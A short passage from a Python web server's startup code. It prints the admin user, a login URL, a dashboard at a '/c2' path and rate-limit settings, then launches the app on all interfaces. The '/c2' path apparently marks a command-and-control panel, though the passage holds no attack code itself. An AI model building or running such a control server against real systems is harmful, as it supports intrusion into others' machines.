    print(f"  Admin user: {ADMIN_USER}")
    print(f"  Login:      http://0.0.0.0:{PORT}/login")
    print(f"  Dashboard:  http://0.0.0.0:{PORT}/c2")
    print(f"  Rate limit: {RATE_LIMIT_MAX}/min (login: {LOGIN_RATE_LIMIT}/min)")
    print(f"  Window:     {RATE_LIMIT_WINDOW}s")
    print("=" * 50)

    app.run(host="0.0.0.0", port=PORT, debug=False)
